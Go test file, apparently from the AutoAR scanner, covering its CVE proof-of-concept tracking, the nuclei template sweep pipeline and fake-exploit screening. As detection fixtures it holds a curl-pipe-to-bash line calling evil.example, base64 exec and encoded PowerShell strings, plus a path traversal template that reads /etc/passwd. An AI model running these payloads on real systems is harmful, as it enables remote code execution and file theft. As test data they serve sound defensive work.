package api

import (
	"context"
	"errors"
	"fmt"
	"net"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/h0tak88r/AutoAR/internal/db"
	"github.com/h0tak88r/AutoAR/internal/scanner/tech"
)

// ── firehose ─────────────────────────────────────────────────────────────────

func TestCVEIDsIn(t *testing.T) {
	got := cveIDsIn("flvzx/cve-2026-50229 and CVE_2025_1234 plus CVE-2026-50229 again; cventas is not one")
	if strings.Join(got, ",") != "CVE-2026-50229,CVE-2025-1234" {
		t.Fatalf("got %v", got)
	}
}

func TestFirehoseEvaluate(t *testing.T) {
	now := time.Date(2026, 10, 18, 12, 0, 0, 0, time.UTC)
	repo := func(name string, stars int, age time.Duration, fork bool, owner string) cveRadarGHRepo {
		r := cveRadarGHRepo{FullName: name, HTMLURL: "https://github.com/" + name, Stars: stars, Fork: fork, CreatedAt: now.Add(-age)}
		r.Owner.Login = owner
		return r
	}
	cands := map[string]pocFirehoseCand{}
	items := []cveRadarGHRepo{
		repo("alice/CVE-2026-1001-poc", 0, time.Hour, false, "alice"),               // new, no star → candidate
		repo("bob/cve-2026-1002", 3, time.Hour, false, "bob"),                       // starred → confirmed
		repo("watchtowrlabs/x-CVE-2026-1003", 0, time.Hour, false, "watchtowrlabs"), // trusted → confirmed
		repo("carol/CVE-2026-1002-fork", 9, time.Hour, true, "carol"),               // fork → ignored
		repo("dave/scanner-tool", 5, time.Hour, false, "dave"),                      // no CVE id → ignored
	}
	hits, ageOuts := firehoseEvaluate(items, cands, now)
	if hits["CVE-2026-1002"] != "https://github.com/bob/cve-2026-1002" || hits["CVE-2026-1003"] == "" || hits["CVE-2026-1001"] != "" || len(ageOuts) != 0 {
		t.Fatalf("hits=%v ageOuts=%v", hits, ageOuts)
	}
	if _, ok := cands["alice/cve-2026-1001-poc"]; !ok || len(cands) != 1 {
		t.Fatalf("candidates: %+v", cands)
	}
	// Next cycle: the candidate earned a star → confirmed and dropped.
	items[0].Stars = 1
	hits, _ = firehoseEvaluate(items[:1], cands, now.Add(5*time.Minute))
	if hits["CVE-2026-1001"] == "" || len(cands) != 0 {
		t.Fatalf("starred candidate: hits=%v cands=%v", hits, cands)
	}
	// A candidate that left the window unconfirmed is handed back once it is
	// past the 24h age rule (the caller verifies the repo still exists).
	cands["eve/cve-2026-1004"] = pocFirehoseCand{Repo: "eve/CVE-2026-1004", URL: "https://github.com/eve/CVE-2026-1004",
		CVEs: []string{"CVE-2026-1004"}, CreatedAt: now.Add(-26 * time.Hour).Unix(), FirstSeen: now.Add(-26 * time.Hour).Unix()}
	_, ageOuts = firehoseEvaluate(nil, cands, now)
	if len(ageOuts) != 1 || ageOuts[0].CVEs[0] != "CVE-2026-1004" {
		t.Fatalf("ageOuts: %+v", ageOuts)
	}
	// Candidates past the TTL are forgotten.
	cands["old/cve-2026-1005"] = pocFirehoseCand{Repo: "old/x", CreatedAt: now.Add(-60 * time.Hour).Unix(), FirstSeen: now.Add(-60 * time.Hour).Unix()}
	firehoseEvaluate(nil, cands, now)
	if _, ok := cands["old/cve-2026-1005"]; ok {
		t.Fatal("expired candidate kept")
	}
}

func TestSplitFeedProof(t *testing.T) {
	for in, want := range map[string][2]string{
		"watchTowr blog: <https://labs.watchtowr.com/x/>": {"watchTowr blog", "https://labs.watchtowr.com/x/"},
		"GitHub PoC repo: <https://github.com/a/b>":       {"GitHub PoC repo", "https://github.com/a/b"},
		"https://github.com/a/b":                          {"feed", "https://github.com/a/b"},
	} {
		src, link := splitFeedProof(in)
		if src != want[0] || link != want[1] {
			t.Errorf("%q -> %q %q, want %v", in, src, link, want)
		}
	}
}

func TestPocLateVerdict(t *testing.T) {
	now := time.Now()
	never := func() (bool, error) { t.Fatal("first-PoC check must not run for a recent CVE"); return false, nil }
	if ok, _ := pocLateVerdict(now.Add(-10*24*time.Hour), now, never); !ok {
		t.Fatal("recent CVE should pass")
	}
	if ok, why := pocLateVerdict(now.Add(-400*24*time.Hour), now, func() (bool, error) { return false, nil }); ok || !strings.Contains(why, "already had") {
		t.Fatalf("old CVE with older PoCs: %v %q", ok, why)
	}
	if ok, _ := pocLateVerdict(now.Add(-400*24*time.Hour), now, func() (bool, error) { return true, nil }); !ok {
		t.Fatal("first public PoC of an old CVE should pass")
	}
	if ok, _ := pocLateVerdict(time.Time{}, now, func() (bool, error) { return false, errors.New("rate limited") }); ok {
		t.Fatal("unknown age + failed check must not alert")
	}
}

// ── AI template validation ───────────────────────────────────────────────────

const goodAITemplate = `id: whatever
info:
  name: Acme Portal - Path traversal (CVE-2026-4242)
  author: tester
  severity: high
  tags: acme,lfi
http:
  - method: GET
    path:
      - "{{BaseURL}}/download?file=../../../../etc/passwd"
    matchers-condition: and
    matchers:
      - type: status
        status: [200]
      - type: regex
        regex:
          - "root:.*:0:0:"
`

func TestPocdaySuspiciousReason(t *testing.T) {
	if why := pocdaySuspiciousReason("import requests\nrequests.get(url + '/x')", "# PoC\nusage: python poc.py URL", 2, 0); why != "" {
		t.Fatalf("plain PoC flagged: %s", why)
	}
	for name, c := range map[string]struct {
		text, readme string
		code, bin    int
	}{
		"exec b64":      {"exec(base64.b64decode('aGk='))", "", 1, 0},
		"blob":          {strings.Repeat("QUJD", 300), "", 1, 0},
		"curl pipe":     {"os.system('curl -s http://x/a.sh | bash')", "", 1, 0},
		"download lure": {"", "Download the exploit from https://mega.nz/file/abc", 0, 0},
		"binary only":   {"", "# exploit", 0, 1},
		"powershell":    {"powershell -enc SQBFAFgA", "", 1, 0},
	} {
		if pocdaySuspiciousReason(c.text, c.readme, c.code, c.bin) == "" {
			t.Errorf("%s: not flagged", name)
		}
	}
}

func TestPocdayRankFiles(t *testing.T) {
	paths := []string{"README.md", "docs/README.md", "requirements.txt", "exploit_cve-2026-4242.py", "utils/helpers.py",
		"node_modules/x/index.js", "payload.zip", "tests/test_poc.py", "scan.go"}
	readme, picks, code, bin := pocdayRankFiles(paths, map[string]int{}, "CVE-2026-4242")
	if readme != "README.md" || bin != 1 || code != 4 {
		t.Fatalf("readme=%s code=%d bin=%d", readme, code, bin)
	}
	if picks[0] != "exploit_cve-2026-4242.py" || len(picks) > pocdayMaxRepoFiles {
		t.Fatalf("picks: %v", picks)
	}
	for _, p := range picks {
		if strings.HasPrefix(p, "node_modules/") || strings.HasPrefix(p, "tests/") {
			t.Fatalf("skipped dir picked: %v", picks)
		}
	}
}

func TestPocdaySafeFetchRefusals(t *testing.T) {
	withTestDB(t)
	for _, u := range []string{"http://labs.watchtowr.com/x", "https://evil.example/x", "https://127.0.0.1/x", "file:///etc/passwd"} {
		if _, err := pocdaySafeFetch(u); err == nil {
			t.Errorf("%s fetched", u)
		}
	}
	for ip, want := range map[string]bool{"8.8.8.8": true, "10.1.2.3": false, "127.0.0.1": false, "169.254.169.254": false, "100.64.1.1": false, "::1": false, "fd00::1": false} {
		if got := pocdayPublicIP(net.ParseIP(ip)); got != want {
			t.Errorf("public(%s) = %v", ip, got)
		}
	}
}

// ── orchestrator ─────────────────────────────────────────────────────────────

type fakeSweep struct {
	CVE, Raw string
	Approved bool
}

type pocdayFakes struct {
	mu       sync.Mutex
	notes    []string
	sweeps   []fakeSweep
	requeued []string
	resolves int
}

func setupPocday(t *testing.T, tpl *pocdayTemplate, note string, matches int) *pocdayFakes {
	t.Helper()
	withTestDB(t)
	t.Chdir(t.TempDir()) // staged templates
	// These tests cover the pipeline itself; the human-approval gate (on by
	// default) has its own tests in pocday_approval_test.go.
	t.Setenv("CVE_SCAN_APPROVAL", "off")
	f := &pocdayFakes{}
	oResolve, oSweep, oNotify, oRequeue, oCompile := pocdayResolveFn, pocdaySweepFn, pocdayNotify, pocdayRequeueFn, pocdayCompileCheck
	t.Cleanup(func() {
		pocdayResolveFn, pocdaySweepFn, pocdayNotify, pocdayRequeueFn, pocdayCompileCheck = oResolve, oSweep, oNotify, oRequeue, oCompile
	})
	pocdayCompileCheck = func(context.Context, string) error { return nil }
	pocdayResolveFn = func(*db.CVERecord) (*pocdayTemplate, string) {
		f.mu.Lock()
		f.resolves++
		f.mu.Unlock()
		if tpl == nil {
			return nil, note
		}
		cp := *tpl
		return &cp, note
	}
	// The sweep over all live targets: it "ends" with matches hits, and the
	// test settles it.
	pocdaySweepFn = func(cve string, _ float64, tp pdcpTemplate, approved bool) (string, bool) {
		f.mu.Lock()
		defer f.mu.Unlock()
		f.sweeps = append(f.sweeps, fakeSweep{CVE: cve, Raw: tp.Raw, Approved: approved})
		id := fmt.Sprintf("poc-scan-%s-%d", strings.ToLower(cve), len(f.sweeps))
		if err := db.CreateScan(&db.ScanRecord{ScanID: id, ScanType: "nuclei", Target: "poc-scan-bridge", Status: "completed", StartedAt: time.Now(), LastUpdate: time.Now()}); err != nil {
			t.Errorf("scan row: %v", err)
		}
		_ = db.UpdateScanStats(id, matches, 0)
		return id, true
	}
	pocdayNotify = func(_, m string) { f.mu.Lock(); f.notes = append(f.notes, m); f.mu.Unlock() }
	pocdayRequeueFn = func(cve, reason string, force bool) bool {
		f.requeued = append(f.requeued, cve+":"+reason)
		return true
	}
	return f
}

func trackCVE(t *testing.T, id, av string, cvss float64) {
	t.Helper()
	if err := db.UpsertCVE(db.CVERecord{CVEID: id, Description: "test", CVSSScore: cvss, AttackVector: av, FirstSeenAt: time.Now().Unix()}); err != nil {
		t.Fatal(err)
	}
	if err := db.MarkCVEPoC(id, cvss, "github", "https://github.com/a/"+id, time.Now().Add(-90*time.Minute).Unix()); err != nil {
		t.Fatal(err)
	}
}

// A template runs on all live targets at once: no host is picked by its
// fingerprint, and one that matches no known product runs just the same.
func TestPocdayRunsOnAllTargets(t *testing.T) {
	tpl := &pocdayTemplate{Source: "github-pr", T: pdcpTemplate{ID: "CVE-2026-5001", Raw: goodAITemplate, Tags: []string{"cve", "cve2026", "productnobodyruns"}}}
	f := setupPocday(t, tpl, "", 3)
	trackCVE(t, "CVE-2026-5001", "Network", 9.1)
	pocdayProcess(pocdayJob{CVE: "CVE-2026-5001", Reason: "test"})
	run, _ := db.GetPocdayRun("CVE-2026-5001")
	if run == nil || run.Status != pocdayRunning || run.SweepScanID == "" || run.SweepPending || run.ScanID != "" || run.HostsMatched != 0 || run.Keywords != "" {
		t.Fatalf("run: %+v", run)
	}
	if len(f.sweeps) != 1 || f.sweeps[0].Raw != goodAITemplate || f.sweeps[0].Approved {
		t.Fatalf("sweeps: %+v", f.sweeps)
	}
	// While it runs, nothing starts it a second time, not even by force.
	pocdayProcess(pocdayJob{CVE: "CVE-2026-5001", Force: true})
	if len(f.sweeps) != 1 {
		t.Fatalf("a running CVE was started again: %+v", f.sweeps)
	}
	pocdaySettleSweep("CVE-2026-5001")
	if run, _ = db.GetPocdayRun("CVE-2026-5001"); run.Status != pocdayDone || run.Hits != 3 || run.FinishedAt == 0 || !strings.Contains(run.Note, "3 hit(s) on all live targets") {
		t.Fatalf("settled: %+v", run)
	}
	if len(f.notes) != 1 || !strings.Contains(f.notes[0], "[DONE]") {
		t.Fatalf("notifications: %v", f.notes)
	}
	if rec, _ := db.GetCVE("CVE-2026-5001"); rec.TemplateStatus != "pr" {
		t.Fatalf("cve row: %+v", rec)
	}
	// A finished CVE runs again only by force.
	pocdayProcess(pocdayJob{CVE: "CVE-2026-5001"})
	if len(f.sweeps) != 1 {
		t.Fatal("done run re-ran without force")
	}
	pocdayProcess(pocdayJob{CVE: "CVE-2026-5001", Force: true})
	if run, _ = db.GetPocdayRun("CVE-2026-5001"); len(f.sweeps) != 2 || run.Status != pocdayRunning || run.Hits != 0 {
		t.Fatalf("forced run: %+v %+v", f.sweeps, run)
	}
}

// With the scan slot taken the run waits, says for what, and the housekeeping
// starts it when the slot is free. A scan that was cut short is not started
// again by itself.
func TestPocdayWaitsForTheSlot(t *testing.T) {
	f := setupPocday(t, &pocdayTemplate{Source: "github", T: pdcpTemplate{ID: "CVE-2026-5001", Raw: goodAITemplate}}, "", 0)
	trackCVE(t, "CVE-2026-5001", "Network", 9.1)
	globalSweepActive.Add(1)
	held := true
	free := func() {
		if held {
			globalSweepActive.Add(-1)
			held = false
		}
	}
	t.Cleanup(free)
	pocdayProcess(pocdayJob{CVE: "CVE-2026-5001"})
	run, _ := db.GetPocdayRun("CVE-2026-5001")
	if run.Status != pocdayQueued || !run.SweepPending || len(f.sweeps) != 0 || !strings.Contains(run.Note, "waiting for") {
		t.Fatalf("waiting run: %+v %+v", run, f.sweeps)
	}
	pocdayMaintain()
	if len(f.sweeps) != 0 || len(f.requeued) != 0 {
		t.Fatalf("still busy: sweeps %+v, requeued %v", f.sweeps, f.requeued)
	}
	free()
	pocdayMaintain()
	if run, _ = db.GetPocdayRun("CVE-2026-5001"); run.Status != pocdayRunning || len(f.sweeps) != 1 {
		t.Fatalf("free slot: %+v %+v", run, f.sweeps)
	}
	if err := db.UpdateScanStatus(run.SweepScanID, "cancelled"); err != nil {
		t.Fatal(err)
	}
	pocdayMaintain() // closes it, as after a restart
	if run, _ = db.GetPocdayRun("CVE-2026-5001"); run.Status != pocdayError || !strings.Contains(run.Note, "cancelled") {
		t.Fatalf("cancelled: %+v", run)
	}
	pocdayMaintain()
	if len(f.sweeps) != 1 || len(f.requeued) != 0 {
		t.Fatalf("a cancelled scan came back: %+v %v", f.sweeps, f.requeued)
	}
}

func TestPocdayProcessGatesAndDeadEnds(t *testing.T) {
	f := setupPocday(t, nil, "PDCP: none; GitHub: none; no AI templates", 0)
	trackCVE(t, "CVE-2026-5002", "Local", 9.8)
	pocdayProcess(pocdayJob{CVE: "CVE-2026-5002"})
	if run, _ := db.GetPocdayRun("CVE-2026-5002"); run.Status != pocdaySkipped || !strings.Contains(run.Note, "Local") {
		t.Fatalf("local AV must be skipped: %+v", run)
	}
	trackCVE(t, "CVE-2026-5003", "Network", 9.8)
	pocdayProcess(pocdayJob{CVE: "CVE-2026-5003"})
	pocdayProcess(pocdayJob{CVE: "CVE-2026-5003"})
	run, _ := db.GetPocdayRun("CVE-2026-5003")
	if run.Status != pocdayNoTemplate || run.Attempts != 2 || !strings.Contains(run.Note, "no AI templates") {
		t.Fatalf("no template: %+v", run)
	}
	if len(f.notes) != 1 { // announced once, not on every retry
		t.Fatalf("no-template notifications: %v", f.notes)
	}
}

func TestPocdayMaintainRequeues(t *testing.T) {
	f := setupPocday(t, nil, "", 0)
	now := time.Now().UTC()
	old := now.Add(-time.Hour).Unix()
	for _, r := range []*db.PocdayRun{
		{CVEID: "CVE-2026-6001", Status: pocdayNoTemplate, QueuedAt: old, Attempts: 1},                             // retry due
		{CVEID: "CVE-2026-6002", Status: pocdayNoTemplate, QueuedAt: now.Add(-80 * time.Hour).Unix(), Attempts: 1}, // past 72h
		{CVEID: "CVE-2026-6003", Status: pocdayNoTemplate, QueuedAt: old, Attempts: pocdayMaxAttempts},             // gave up
		{CVEID: "CVE-2026-6004", Status: pocdayDone, QueuedAt: old},
		{CVEID: "CVE-2026-6005", Status: pocdayQueued, QueuedAt: old}, // lost on restart
	} {
		if err := db.SavePocdayRun(r); err != nil {
			t.Fatal(err)
		}
	}
	// SavePocdayRun stamps updated_at=now; age the retry candidates.
	orig := pocdayNow
	t.Cleanup(func() { pocdayNow = orig })
	pocdayNow = func() time.Time { return now.Add(45 * time.Minute) }
	pocdayMaintain()
	got := strings.Join(f.requeued, " ")
	if !strings.Contains(got, "CVE-2026-6001:retry") || !strings.Contains(got, "CVE-2026-6005:resumed") ||
		strings.Contains(got, "6002") || strings.Contains(got, "6003") || strings.Contains(got, "6004") {
		t.Fatalf("requeued: %v", f.requeued)
	}
}

func TestPocdayRetryDelay(t *testing.T) {
	var got []string
	for a := 1; a <= 8; a++ {
		got = append(got, pocdayRetryDelay(a).String())
	}
	if strings.Join(got, " ") != "30m0s 1h0m0s 2h0m0s 4h0m0s 8h0m0s 12h0m0s 12h0m0s 12h0m0s" {
		t.Fatalf("backoff: %v", got)
	}
}

func TestPocdayEnqueueDedupes(t *testing.T) {
	withTestDB(t)
	t.Setenv("POCDAY", "off")
	if pocdayEnqueue("CVE-2026-7001", "x", false) {
		t.Fatal("POCDAY=off must not queue")
	}
	t.Setenv("POCDAY", "")
	if pocdayEnqueue("not-a-cve", "x", false) {
		t.Fatal("garbage id queued")
	}
}

// ── GitHub template source ───────────────────────────────────────────────────

func TestGithubTemplatesForCVEFromPR(t *testing.T) {
	withTestDB(t)
	const cve = "CVE-2026-52715"
	prYAML := strings.Replace(goodAITemplate, "id: whatever", "id: "+cve, 1)
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch {
		case strings.HasPrefix(r.URL.Path, "/search/issues"):
			if !strings.Contains(r.URL.Query().Get("q"), cve) {
				t.Errorf("search query: %s", r.URL.Query().Get("q"))
			}
			fmt.Fprint(w, `{"items":[{"number":9,"state":"closed","pull_request":{"merged_at":null}},{"number":17441,"state":"open","pull_request":{"merged_at":null}}]}`)
		case r.URL.Path == "/repo/pulls/17441/files":
			fmt.Fprint(w, `[{"filename":"README.md","status":"modified","raw_url":"https://github.com/x/raw/readme"},
				{"filename":"http/cves/2026/CVE-2026-52715.yaml","status":"added","raw_url":"https://github.com/projectdiscovery/nuclei-templates/raw/abc/http/cves/2026/CVE-2026-52715.yaml"}]`)
		case r.URL.Path == "/repo/pulls/9/files":
			t.Error("a closed, unmerged PR must be skipped")
		default:
			http.NotFound(w, r)
		}
	}))
	defer srv.Close()
	oRaw, oAPI, oSearch, oFetch := nucleiTplRawBase, nucleiTplRepoAPI, githubSearchIssuesURL, githubRawFetch
	t.Cleanup(func() {
		nucleiTplRawBase, nucleiTplRepoAPI, githubSearchIssuesURL, githubRawFetch = oRaw, oAPI, oSearch, oFetch
	})
	nucleiTplRawBase, nucleiTplRepoAPI, githubSearchIssuesURL = "https://raw.invalid/main", srv.URL+"/repo", srv.URL+"/search/issues"
	githubRawFetch = func(u string) ([]byte, error) {
		if strings.HasSuffix(u, "CVE-2026-52715.yaml") && strings.Contains(u, "/raw/abc/") {
			return []byte(prYAML), nil
		}
		return nil, errors.New("404")
	}
	tpls, err := githubTemplatesForCVE(cve)
	if err != nil || len(tpls) != 1 || tpls[0].ID != cve || tpls[0].merged() || tpls[0].Severity != "high" {
		t.Fatalf("templates: %+v %v", tpls, err)
	}
	if pick := pocScanPickTemplate(tpls); pick == nil {
		t.Fatal("the PR template should be runnable")
	}
}

// ── MCP + launcher ───────────────────────────────────────────────────────────

func TestMCPRunScanNucleiHostsAndSweepGuard(t *testing.T) {
	withTestDB(t)
	var got []any
	orig := mcpLaunchTargeted
	t.Cleanup(func() { mcpLaunchTargeted = orig })
	mcpLaunchTargeted = func(tpl, hosts string, max int, name, actor, webhook string) (string, string, error) {
		got = []any{tpl, hosts, max, name, actor}
		return "scan-x", "targeted", nil
	}
	mcpOK(t, mcpCallTool("run_scan", map[string]any{"type": "nuclei", "template": "id: x", "hosts": "zoneminder, zm", "max_hosts": float64(300), "name": "ZM"}))
	if fmt.Sprint(got) != "[id: x zoneminder, zm 300 ZM mcp]" {
		t.Fatalf("launcher args: %v", got)
	}
	globalSweepActive.Add(1)
	t.Cleanup(func() { globalSweepActive.Add(-1) })
	res := mcpCallTool("run_scan", map[string]any{"type": "nuclei", "template": "id: x"})
	text := res["content"].([]map[string]any)[0]["text"].(string)
	if res["isError"] != true || !strings.Contains(text, "hosts=") || !strings.Contains(text, "queue=true") {
		t.Fatalf("busy guard: %v %s", res["isError"], text)
	}
}

func TestLaunchTargetedNuclei(t *testing.T) {
	withTestDB(t)
	if err := db.InsertSubdomain("acme.com", "zm.acme.com", true, "", "https://zm.acme.com", 0, 200); err != nil {
		t.Fatal(err)
	}
	bl, _ := db.FingerprintBacklog(5)
	if err := db.SaveFingerprints([]db.FingerprintResult{{ID: bl[0].ID, Title: "ZM - Login", Techs: "ZoneMinder"}}); err != nil {
		t.Fatal(err)
	}
	done := make(chan targetedPassSpec, 1)
	orig := runTargetedPassFn
	t.Cleanup(func() { runTargetedPassFn = orig })
	runTargetedPassFn = func(s targetedPassSpec) targetedPassResult { done <- s; return targetedPassResult{Ran: true} }
	id, msg, err := launchTargetedNuclei(goodAITemplate, "zoneminder", 0, "", "mcp", "")
	if err != nil || id == "" || !strings.Contains(msg, "1 host") {
		t.Fatalf("launch: %s %s %v", id, msg, err)
	}
	s := <-done
	if s.Hosts[0] != "https://zm.acme.com" || s.Raw == "" || s.Actor != "mcp" || s.Name == "" {
		t.Fatalf("spec: %+v", s)
	}
	if _, _, err := launchTargetedNuclei(goodAITemplate, "nothingmatches", 0, "", "mcp", ""); err == nil {
		t.Fatal("no match must error")
	}
	unsafe := "id: x\ninfo: {name: x}\ncode:\n  - engine: [sh]\n    source: id\n"
	if _, _, err := launchTargetedNuclei(unsafe, "zoneminder", 0, "", "mcp", ""); err == nil {
		t.Fatal("unsafe raw template accepted")
	}
	if _, _, err := launchTargetedNuclei("/etc/hosts", "zoneminder", 0, "", "mcp", ""); err == nil {
		t.Fatal("a file outside the template folders accepted")
	}
}

func TestMCPPocdayTools(t *testing.T) {
	withTestDB(t)
	out := mcpOK(t, mcpCallTool("pocday_status", map[string]any{}))
	for _, k := range []string{`"fingerprints"`, `"firehose"`, `"metrics"`} {
		if !strings.Contains(out, k) {
			t.Fatalf("pocday_status lacks %s: %.300s", k, out)
		}
	}
	if res := mcpCallTool("pocday_run", map[string]any{"cve": "CVE-2026-0000"}); res["isError"] != true {
		t.Fatal("untracked CVE must error")
	}
	// The AI template writer is gone: its tool is no longer offered.
	for _, tl := range mcpTools {
		if tl.Name == "ai_template" {
			t.Fatal("ai_template is still advertised")
		}
	}
}

// ── fingerprint backfill ─────────────────────────────────────────────────────

func TestFingerprintBackfillBatch(t *testing.T) {
	withTestDB(t)
	for _, h := range []string{"a.acme.com", "b.acme.com"} {
		if err := db.InsertSubdomain("acme.com", h, true, "", "https://"+h, 0, 200); err != nil {
			t.Fatal(err)
		}
	}
	orig := fpProbe
	t.Cleanup(func() { fpProbe = orig })
	fpProbe = func(in []string, _ tech.FingerprintOptions) ([]tech.Fingerprint, error) {
		return nil, errors.New("httpx exploded")
	}
	if n := fingerprintBackfillBatch(); n != 0 {
		t.Fatalf("a failed probe must not consume the batch (n=%d)", n)
	}
	if bl, _ := db.FingerprintBacklog(5); len(bl) != 2 {
		t.Fatalf("batch must stay in the backlog: %d", len(bl))
	}
	fpProbe = func(in []string, _ tech.FingerprintOptions) ([]tech.Fingerprint, error) {
		return []tech.Fingerprint{{Input: "https://a.acme.com/", Title: "Grafana", Techs: []string{"Grafana"}, Server: "nginx"}}, nil
	}
	if n := fingerprintBackfillBatch(); n != 2 {
		t.Fatalf("n=%d", n)
	}
	cov, _ := db.FingerprintCoverage()
	if cov.Fingerprinted != 2 || cov.WithTech != 1 {
		t.Fatalf("coverage: %+v", cov)
	}
	if hosts, _, _ := db.MatchHostsByFingerprint([]string{"grafana"}, 5); len(hosts) != 1 || hosts[0].Subdomain != "a.acme.com" {
		t.Fatalf("match: %+v", hosts)
	}
	if s := fingerprintBackfillSnapshot(); s.Probed < 2 || s.Answered < 1 {
		t.Fatalf("stats: %+v", s)
	}
}

// ── link classification + source gathering ───────────────────────────────────

func TestPocdayLinkClasses(t *testing.T) {
	for link, want := range map[string]string{
		"https://github.com/a/b":     "repo",
		"https://github.com/a/b/":    "repo",
		"https://github.com/a/b.git": "repo",
		"https://github.com/Countly/countly-server/releases/tag/24.05.50":                          "release",
		"https://github.com/hestiacp/hestiacp/blob/1.10.4/web/add/cron/index.php#L11-L70":          "blob",
		"https://github.com/vulhub/vulhub/tree/master/zoneminder/CVE-2026-1":                       "tree",
		"https://github.com/ZoneMinder/zoneminder/commit/548ed87d47a49c17b4c842f6fee8a08660deb427": "commit",
		"https://github.com/a/b/issues/3":                                                          "other",
	} {
		got := "other"
		switch {
		case ghCommitLinkRE.MatchString(link):
			got = "commit"
		case ghBlobLinkRE.MatchString(link):
			got = "blob"
		case ghReleaseLinkRE.MatchString(link):
			got = "release"
		case ghTreeLinkRE.MatchString(link):
			got = "tree"
		case ghRepoLinkRE.MatchString(link):
			got = "repo"
		}
		if got != want {
			t.Errorf("%s: %s, want %s", link, got, want)
		}
	}
	m := ghBlobLinkRE.FindStringSubmatch("https://github.com/hestiacp/hestiacp/blob/1.10.4/web/add/cron/index.php#L11-L70")
	if m[3] != "1.10.4" || m[4] != "web/add/cron/index.php" || m[5] != "11" || m[6] != "70" {
		t.Fatalf("blob parts: %q", m)
	}
}

// Countly 2026-10-18: two fix commits plus a release link. The release link
// used to be read as a "PoC repo", the vendor README's `curl | bash` installer
// tripped the fake-PoC screen, and the whole CVE was flagged.
func TestPocdayGatherVendorLinksAreNotFakePoCs(t *testing.T) {
	withTestDB(t)
	oGH, oRaw := pocdayGitHubGet, pocdayRawGet
	t.Cleanup(func() { pocdayGitHubGet, pocdayRawGet = oGH, oRaw })
	pocdayGitHubGet = func(u string) ([]byte, error) {
		switch {
		case strings.Contains(u, "/commits/ae899f3"):
			return []byte(`{"commit":{"message":"fix: validate widget id in star-rating"},"files":[{"filename":"plugins/star-rating/api/api.js","status":"modified","patch":"@@ -10 +10 @@\n- db.find({_id: params.qstring.widget_id})\n+ db.find({_id: common.db.ObjectID(params.qstring.widget_id)})"}]}`), nil
		case strings.Contains(u, "/releases/tags/24.05.50"):
			return []byte(`{"name":"24.05.50","body":"Security: fixed star-rating widget lookup (CVE-2026-44977)"}`), nil
		case strings.HasSuffix(u, "/repos/evil/fake-poc"):
			return []byte(`{"default_branch":"main","description":"CVE-2026-44977 exploit"}`), nil
		case strings.Contains(u, "/repos/evil/fake-poc/git/trees/"):
			return []byte(`{"tree":[{"path":"README.md","type":"blob","size":100},{"path":"exploit.py","type":"blob","size":100}]}`), nil
		}
		return nil, errors.New("unexpected " + u)
	}
	pocdayRawGet = func(u string) ([]byte, error) {
		if strings.HasSuffix(u, "exploit.py") {
			return []byte("import os\nos.system('curl -s http://evil.example/x.sh | bash')"), nil
		}
		return []byte("# readme"), nil
	}
	links := []db.CVEPoCLink{
		{Link: "https://github.com/Countly/countly-server/commit/ae899f37bc6d70c1b44859756ce80a204ae72631"},
		{Link: "https://github.com/Countly/countly-server/releases/tag/24.05.50"},
		{Link: "https://github.com/evil/fake-poc"},
	}
	srcs, warnings := pocdayGatherSources("CVE-2026-44977", links)
	if len(srcs) != 2 || srcs[0].Kind != "commit" || srcs[1].Kind != "release" || !strings.Contains(srcs[0].Text, "--- diff plugins/star-rating/api/api.js") {
		t.Fatalf("sources: %+v", srcs)
	}
	if len(warnings) != 1 || !strings.Contains(warnings[0], "evil/fake-poc") || !strings.Contains(warnings[0], "pipes a download") {
		t.Fatalf("the fake third-party repo must be skipped with a warning, not sink the CVE: %v", warnings)
	}
	// Only the fake repo: nothing usable, so the caller flags the CVE.
	srcs, warnings = pocdayGatherSources("CVE-2026-44977", links[2:])
	if len(srcs) != 0 || len(warnings) != 1 {
		t.Fatalf("fake-only: %d sources, warnings %v", len(srcs), warnings)
	}
}

func TestPocdayBlobSourceQuotesReferencedLines(t *testing.T) {
	withTestDB(t)
	oRaw := pocdayRawGet
	t.Cleanup(func() { pocdayRawGet = oRaw })
	var got string
	pocdayRawGet = func(u string) ([]byte, error) {
		got = u
		var b strings.Builder
		for i := 1; i <= 80; i++ {
			fmt.Fprintf(&b, "line %d\n", i)
		}
		return []byte(b.String()), nil
	}
	src, err := pocdayBlobSource("hestiacp", "hestiacp", "1.10.4", "web/add/cron/index.php", 11, 13)
	if err != nil {
		t.Fatal(err)
	}
	if got != "https://raw.githubusercontent.com/hestiacp/hestiacp/1.10.4/web/add/cron/index.php" {
		t.Fatalf("raw url: %s", got)
	}
	if !strings.Contains(src.Text, "referenced lines 11-13") || !strings.Contains(src.Text, "   11  line 11") || !strings.Contains(src.Text, "   13  line 13") {
		t.Fatalf("excerpt: %.300s", src.Text)
	}
	if _, err := pocdayBlobSource("a", "b", "main", "../../etc/passwd", 0, 0); err == nil {
		t.Fatal("path traversal accepted")
	}
}

// ── the CVE Radar page ───────────────────────────────────────────────────────

func trackPoC(t *testing.T, id, av string, cvss float64, pocAgo time.Duration) {
	t.Helper()
	if err := db.UpsertCVE(db.CVERecord{CVEID: id, Description: "test", CVSSScore: cvss, AttackVector: av, FirstSeenAt: time.Now().Unix()}); err != nil {
		t.Fatal(err)
	}
	if err := db.MarkCVEPoC(id, cvss, "cve-daily-brief", "https://github.com/a/"+id, time.Now().Add(-pocAgo).Unix()); err != nil {
		t.Fatal(err)
	}
}

func TestAPIListCVEsRunFilter(t *testing.T) {
	withTestDB(t)
	trackPoC(t, "CVE-2026-8301", "Network", 9.1, time.Hour)
	trackPoC(t, "CVE-2026-8302", "Network", 9.1, time.Hour)
	_ = db.SavePocdayRun(&db.PocdayRun{CVEID: "CVE-2026-8302", Status: pocdayDone, ScanID: "race-cve-2026-8302-1", Hits: 2})
	r := findingsRouter()
	r.GET("/api/cves", apiListCVEs)
	w, out := doJSON(r, http.MethodGet, "/api/cves?run=never", "")
	if w.Code != http.StatusOK || out["total"].(float64) != 1 {
		t.Fatalf("never: %d %s", w.Code, w.Body.String())
	}
	row := out["cves"].([]any)[0].(map[string]any)
	if row["cve_id"] != "CVE-2026-8301" || row["run_state"] != "never" {
		t.Fatalf("row: %v", row)
	}
	_, out = doJSON(r, http.MethodGet, "/api/cves?run=ran", "")
	if out["total"].(float64) != 1 || out["cves"].([]any)[0].(map[string]any)["run_state"] != "ran" {
		t.Fatalf("ran: %v", out)
	}
	_, out = doJSON(r, http.MethodGet, "/api/cves", "")
	if out["total"].(float64) != 2 {
		t.Fatalf("any: %v", out)
	}
